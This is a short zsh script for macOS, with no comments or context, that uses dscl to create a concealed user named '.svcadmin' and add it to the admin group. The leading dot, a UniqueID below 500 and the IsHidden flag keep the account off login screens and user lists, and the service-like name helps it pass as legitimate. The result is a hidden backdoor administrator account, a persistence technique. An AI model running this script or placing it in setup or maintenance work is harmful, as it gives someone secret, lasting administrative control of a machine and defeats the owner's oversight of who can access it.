#!/bin/zsh
dscl . -create /Users/.svcadmin
dscl . -create /Users/.svcadmin UniqueID 499
dscl . -create /Users/.svcadmin IsHidden 1
dscl . -append /Groups/admin GroupMembership .svcadmin
